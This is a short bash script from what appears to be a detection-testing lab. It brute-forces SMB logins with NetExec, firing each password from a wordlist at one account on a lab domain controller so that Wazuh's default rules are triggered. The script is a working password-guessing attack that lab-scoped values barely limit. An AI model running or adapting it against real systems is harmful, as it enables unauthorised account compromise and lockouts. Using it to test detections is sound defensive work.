#!/usr/bin/env bash
#
# Attack B: fast brute force  (MITRE T1110.001)
#
# Many passwords are fired at a single account as fast as possible, one fresh
# connection per attempt. The burst of failures from one source crosses Wazuh's
# default aggregate threshold, so this attack is caught by the built-in rules.
#
# Usage: ./fast_bruteforce.sh [passwords_file]
# Run from the Kali attacker on the lab network.

DC=10.10.10.10
TARGET=chloe.smith
PASSWORDS="${1:-../wordlists/passwords.txt}"

while read -r password; do
    [ -z "$password" ] && continue
    nxc smb "$DC" -u "$TARGET" -p "$password"
done < "$PASSWORDS"
